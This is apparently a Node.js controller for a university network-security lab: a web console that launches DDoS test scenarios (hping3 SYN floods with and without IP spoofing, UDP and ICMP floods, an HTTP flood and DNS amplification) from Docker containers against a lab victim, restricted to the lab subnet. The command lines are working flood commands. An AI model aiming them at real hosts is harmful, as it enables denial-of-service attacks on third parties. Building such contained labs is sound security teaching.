#!/usr/bin/env node
/**
 * Standalone Traffic Generator Console (Attacker Web Controller)
 * DUT PBL3 · Network Security Lab
 */
const http = require("http");
const path = require("path");
const fs = require("fs");
const { spawn, exec, execFile } = require("child_process");

// Resolve express & ws from local or ../dashboard/node_modules
function loadDep(name) {
  try {
    return require(name);
  } catch (e) {
    const fallbackPath = path.join(__dirname, "..", "dashboard", "node_modules", name);
    if (fs.existsSync(fallbackPath)) {
      return require(fallbackPath);
    }
    throw new Error(`Cannot find module '${name}'. Run npm install in dashboard/ or attacker_dashboard/.`);
  }
}

const express = loadDep("express");
const { WebSocketServer } = loadDep("ws");

// Parse CLI flags
const args = process.argv.slice(2);
function getArg(flag, fallback) {
  const idx = args.indexOf(flag);
  if (idx >= 0 && idx + 1 < args.length) return args[idx + 1];
  return fallback;
}

const PORT = parseInt(getArg("--port", process.env.PORT || "4000"), 10);
// Mac dinh chi nghe tren localhost: trang nay DIEU KHIEN tan cong nen khong mo ra LAN.
const HOST = getArg("--host", process.env.HOST || "127.0.0.1");
const ROOT_DIR = path.join(__dirname, "..");

// ===== Lab Docker: phat tai TU container attacker (khong con sudo tren host) =====
const VICTIM = getArg("--victim", process.env.VICTIM || "172.30.0.10");
const ATTACKER = getArg("--attacker", process.env.ATTACKER || "attacker1"); // container phat tai
const ATTACKER_CONTAINERS = ["attacker1", "attacker2", "attacker3", "attacker4", "attacker5", "attacker6"];
const LAB_SUBNET = /^172\.30\.0\.\d{1,3}$/;  // chi cho phep target/reflector trong mang lab

// Chi cho phep IP trong mang lab: chong tro tan cong ra IP ngoai VA chong chen tham so '-...'
function validLabIp(ip) { return typeof ip === "string" && LAB_SUBNET.test(ip.trim()); }
function clampPps(v) { const n = parseInt(v, 10); return Number.isFinite(n) ? Math.min(5000, Math.max(10, n)) : 200; }
function clampPort(v) { const n = parseInt(v, 10); return Number.isFinite(n) && n > 0 && n < 65536 ? n : 80; }

const app = express();
app.use(express.json());
app.use(express.static(path.join(__dirname, "public")));

let activeScenario = null; // { name, desc, target, port, pid, startTime, pps }
let currentProcess = null;
let eventLogs = [];
let wss = null;

function addLog(level, msg) {
  const item = {
    id: Date.now() + "_" + Math.random().toString(36).substr(2, 4),
    time: new Date().toLocaleTimeString(),
    level, // 'info', 'warn', 'err', 'success'
    msg,
  };
  eventLogs.push(item);
  if (eventLogs.length > 200) eventLogs.shift();
  broadcast({ type: "log", data: item });
}

function broadcast(obj) {
  if (!wss || !wss.clients) return;
  const raw = JSON.stringify(obj);
  wss.clients.forEach((c) => {
    if (c.readyState === 1) c.send(raw);
  });
}

function broadcastStatus() {
  broadcast({
    type: "status",
    data: {
      active: !!activeScenario,
      scenario: activeScenario,
    },
  });
}

// Kill running attack process & background tools
function stopCurrentAttack() {
  return new Promise((resolve) => {
    const proc = currentProcess;   // chup bien cuc bo -> timer khong giet nham tien trinh MOI
    currentProcess = null;
    if (proc) {
      try {
        proc.kill("SIGINT");
        setTimeout(() => { try { proc.kill("SIGKILL"); } catch (e) {} }, 500);
      } catch (e) {}
    }
    // Dung moi cong cu tan cong BEN TRONG cac container attacker (ten container co dinh -> an toan)
    const killIn = ATTACKER_CONTAINERS
      .map((c) => `docker exec ${c} pkill -f 'hping3|http_flood.py|dns_amp.py' 2>/dev/null`)
      .join("; ");
    exec(killIn + "; true", () => {
      if (activeScenario) {
        addLog("warn", `[DỪNG] Đã ngắt kịch bản ${activeScenario.name} (${activeScenario.desc}). Hệ thống về IDLE.`);
      }
      activeScenario = null;
      broadcastStatus();
      resolve();
    });
  });
}

// -------------------------------------------------------------
// Environment Check Helpers
// -------------------------------------------------------------
// Kiem tra cong cu BEN TRONG container attacker (ten cong cu la hang so trong code -> an toan)
function checkBinary(name) {
  return new Promise((resolve) => {
    execFile("docker", ["exec", ATTACKER, "sh", "-c", `command -v ${name}`], (err, stdout) => {
      resolve(!err && !!(stdout || "").trim());
    });
  });
}

function checkPythonModule(mod) {
  return new Promise((resolve) => {
    execFile("docker", ["exec", ATTACKER, "python3", "-c", `import ${mod}`], (err) => resolve(!err));
  });
}

async function performEnvironmentCheck(logToWeb = true) {
  // Container attacker chua chay / docker loi?
  const up = await new Promise((r) => execFile("docker", ["inspect", "-f", "{{.State.Running}}", ATTACKER], (e, o) => r(!e && (o || "").trim() === "true")));
  if (!up) {
    if (logToWeb) {
      addLog("err", `❌ [MÔI TRƯỜNG] Không thấy container '${ATTACKER}' đang chạy.`);
      addLog("info", "👉 Khởi động lab: docker compose up -d --build");
    }
    return { ok: false, missing: ["container"], installCmd: "docker compose up -d --build" };
  }
  const missing = [];
  if (!(await checkBinary("hping3"))) missing.push("hping3");
  if (!(await checkBinary("python3"))) missing.push("python3");
  if (!(await checkPythonModule("scapy"))) missing.push("scapy");

  if (missing.length === 0) {
    if (logToWeb) addLog("success", `✅ [MÔI TRƯỜNG SẴN SÀNG] Container ${ATTACKER} đã có hping3, python3, scapy. Phát tải được cả 6 kịch bản vào ${VICTIM}.`);
    return { ok: true, missing: [] };
  }
  if (logToWeb) {
    addLog("warn", `⚠️ [KIỂM TRA] Container ${ATTACKER} còn thiếu: ${missing.join(", ")}.`);
    addLog("info", "👉 Dựng lại image lab: docker compose up -d --build");
  }
  return { ok: false, missing, installCmd: "docker compose up -d --build" };
}

// 1. Pre-flight Target Check (Ping + HTTP Probe)
app.post("/api/check", (req, res) => {
  const target = (req.body.target || "").trim();
  const port = clampPort(req.body.port);

  if (!validLabIp(target)) {
    return res.status(400).json({ ok: false, error: "Target phải là IP trong mạng lab 172.30.0.0/24 (vd 172.30.0.10)" });
  }

  // Buoc 1: Do kha nang ket noi TU container attacker bang hping3 ICMP (image khong co 'ping').
  // execFile (khong qua shell) + target da kiem -> khong the chen lenh.
  execFile("docker", ["exec", ATTACKER, "hping3", "--icmp", "-c", "1", target], { timeout: 3000 }, (pingErr, pingStdout, pingStderr) => {
    const out = (pingStdout || "") + (pingStderr || "");
    const recv = out.match(/(\d+)\s+packets received/);
    const pingOk = recv ? parseInt(recv[1], 10) > 0 : !pingErr;
    let pingMs = null;
    const m = out.match(/rtt=([0-9.]+)/);
    if (m) pingMs = parseFloat(m[1]);

    // Bước 2: Thử HTTP GET tới máy chủ Web Victim
    const t0 = Date.now();
    const probeReq = http.get(
      {
        host: target,
        port: port,
        path: "/",
        timeout: 2000,
      },
      (probeRes) => {
        const httpMs = Date.now() - t0;
        probeRes.resume();
        const httpOk = probeRes.statusCode >= 200 && probeRes.statusCode < 500;
        addLog(
          httpOk ? "success" : "warn",
          `[Check Target] ${target}:${port} ── Ping: ${pingOk ? pingMs + "ms" : "ERR"} | HTTP ${probeRes.statusCode} (${httpMs}ms)`
        );
        res.json({
          ok: true,
          target,
          port,
          ping: { ok: pingOk, ms: pingMs },
          http: { ok: httpOk, code: probeRes.statusCode, ms: httpMs },
        });
      }
    );

    probeReq.on("error", (err) => {
      const httpMs = Date.now() - t0;
      addLog(
        "warn",
        `[Check Target] ${target}:${port} ── Ping: ${pingOk ? pingMs + "ms" : "ERR"} | HTTP Lỗi: ${err.message}`
      );
      res.json({
        ok: true,
        target,
        port,
        ping: { ok: pingOk, ms: pingMs },
        http: { ok: false, code: null, ms: httpMs, error: err.message },
      });
    });

    probeReq.on("timeout", () => {
      probeReq.destroy();
      res.json({
        ok: true,
        target,
        port,
        ping: { ok: pingOk, ms: pingMs },
        http: { ok: false, code: null, ms: 2000, error: "HTTP Timeout (2s)" },
      });
    });
  });
});

// 2. Start Test Scenario
app.post("/api/attack/start", async (req, res) => {
  const scenario = req.body.scenario;
  const target = (req.body.target || VICTIM).trim();
  const port = clampPort(req.body.port);
  const reflector = (req.body.reflector || "172.30.0.30").trim();
  const pps = clampPps(req.body.pps);

  // Khoa muc tieu trong mang lab -> khong the tro tan cong ra IP ngoai (an toan + dung Docker-only)
  if (!validLabIp(target)) {
    return res.status(400).json({ ok: false, error: `Target "${target}" ngoài mạng lab 172.30.0.0/24. Chỉ tấn công victim ${VICTIM} của lab.` });
  }
  if (scenario === "DNS" && !validLabIp(reflector)) {
    return res.status(400).json({ ok: false, error: `Reflector "${reflector}" ngoài mạng lab 172.30.0.0/24.` });
  }

  // Kiem tra container attacker co du cong cu (tools nam san trong image)
  if (["A", "B", "U", "I"].includes(scenario) && !(await checkBinary("hping3"))) {
    addLog("err", `❌ Container ${ATTACKER} chưa có 'hping3'. Dựng lại lab: docker compose up -d --build`);
    return res.status(400).json({ ok: false, error: `Container ${ATTACKER} thiếu hping3 (docker compose up -d --build)` });
  }
  if (["C", "DNS"].includes(scenario) && !(await checkBinary("python3"))) {
    addLog("err", `❌ Container ${ATTACKER} chưa có 'python3'.`);
    return res.status(400).json({ ok: false, error: `Container ${ATTACKER} thiếu python3` });
  }
  if (scenario === "DNS" && !(await checkPythonModule("scapy"))) {
    addLog("err", `❌ Container ${ATTACKER} thiếu thư viện scapy.`);
    return res.status(400).json({ ok: false, error: `Container ${ATTACKER} thiếu scapy` });
  }

  await stopCurrentAttack();

  const name = scenario || "A";
  const us = Math.max(10, Math.floor(1000000 / pps));
  let desc = "", inner = null;

  switch (scenario) {
    case "A": // L4 TCP SYN 1 nguon that
      desc = "L4 TCP SYN Flood (1 nguồn thật)";
      inner = ["hping3", "-S", "-p", String(port), "-i", `u${us}`, "-q", target]; break;
    case "B": // L4 TCP SYN gia mao IP (botnet)
      desc = "L4 TCP SYN Flood (giả mạo IP / botnet)";
      inner = ["hping3", "-S", "-p", String(port), "--rand-source", "-i", `u${us}`, "-q", target]; break;
    case "C": // L7 HTTP flood paced (script trong container tai /app)
      desc = "L7 HTTP Flood (có điều tiết nhịp)";
      inner = ["python3", "/app/http_flood.py", target, "-p", String(port), "-t", "20", "--pps", String(pps), "-d", "999999"]; break;
    case "U": // L4 UDP volumetric
      desc = "L4 UDP Volumetric Flood";
      inner = ["hping3", "--udp", "-p", String(port), "-i", `u${us}`, "-q", target]; break;
    case "I": // L3 ICMP ping flood
      desc = "L3 ICMP Ping Flood";
      inner = ["hping3", "--icmp", "-i", `u${us}`, "-q", target]; break;
    case "DNS": // DNS amplification (reflection)
      desc = "DNS Amplification (reflection qua reflector)";
      inner = ["python3", "/app/dns_amp.py", reflector, "--victim", target, "--pps", String(pps)]; break;
    default:
      return res.status(400).json({ ok: false, error: `Kịch bản không hợp lệ: ${scenario}` });
  }

  // Phat tai TU container attacker (docker exec) - khong con sudo tren host
  const cmd = ["docker", "exec", ATTACKER, ...inner];
  addLog("info", `[KÍCH HOẠT] ${name} — ${desc} ➔ ${ATTACKER} ⟶ ${target}:${port} (pps=${pps})`);

  try {
    currentProcess = spawn(cmd[0], cmd.slice(1), {
      detached: false,
      stdio: ["ignore", "pipe", "pipe"],
    });

    activeScenario = {
      name,
      desc,
      target,
      port,
      reflector,
      pps,
      cmdStr: cmd.join(" "),
      startTime: Date.now(),
      pid: currentProcess.pid,
    };

    currentProcess.stdout.on("data", (data) => {
      const line = data.toString().trim();
      if (line) addLog("info", `[${name}] ${line}`);
    });

    currentProcess.stderr.on("data", (data) => {
      const line = data.toString().trim();
      if (line) {
        addLog("warn", `[${name}] ${line}`);
        if (line.includes("command not found") && line.includes("hping3")) {
          addLog("err", "👉 Lỗi thiếu 'hping3': Mở terminal chạy lệnh: sudo apt install -y hping3");
        }
      }
    });

    currentProcess.on("exit", (code) => {
      addLog("info", `[${name}] Tiến trình kết thúc (exit code: ${code}).`);
      activeScenario = null;
      currentProcess = null;
      broadcastStatus();
    });

    broadcastStatus();
    res.json({ ok: true, active: true, scenario: activeScenario });
  } catch (err) {
    addLog("err", `[LỖI] Không thể spawn lệnh: ${err.message}`);
    res.status(500).json({ ok: false, error: err.message });
  }
});

// 3. Stop Attack
app.post("/api/attack/stop", async (req, res) => {
  await stopCurrentAttack();
  res.json({ ok: true, active: false });
});

// 4. Status API
app.get("/api/status", (req, res) => {
  res.json({
    active: !!activeScenario,
    scenario: activeScenario,
    logs: eventLogs.slice(-50),
  });
});

// 5. Environment Check API
app.get("/api/env-check", async (req, res) => {
  const result = await performEnvironmentCheck(false);
  res.json(result);
});

const server = http.createServer(app);
wss = new WebSocketServer({ server });

wss.on("connection", (ws) => {
  ws.send(
    JSON.stringify({
      type: "init",
      data: {
        active: !!activeScenario,
        scenario: activeScenario,
        logs: eventLogs.slice(-50),
      },
    })
  );
});

server.listen(PORT, HOST, () => {
  console.log(`=======================================================`);
  console.log(`  🧪 Traffic Generator Console (DUT PBL3 Attacker Controller)`);
  console.log(`  📡 Web Console: http://${HOST === "0.0.0.0" ? "localhost" : HOST}:${PORT}`);
  console.log(`  🛑 Emergency stop: Ctrl+C or Click 'STOP' in Browser`);
  console.log(`=======================================================`);
  addLog("info", `Bảng điều khiển đã khởi động tại cổng ${PORT}. Sẵn sàng phát tải (victim lab: ${VICTIM}, container: ${ATTACKER}).`);
  // Tự động kiểm tra công cụ khi khởi động và thông báo lên giao diện
  performEnvironmentCheck(true);
});

// Dam bao dung moi tan cong trong container khi dong server (Ctrl+C / kill)
let shuttingDown = false;
function gracefulExit() {
  if (shuttingDown) return;
  shuttingDown = true;
  stopCurrentAttack().finally(() => process.exit(0));
  setTimeout(() => process.exit(0), 2000); // chot cung neu docker exec treo
}
process.on("SIGINT", gracefulExit);
process.on("SIGTERM", gracefulExit);
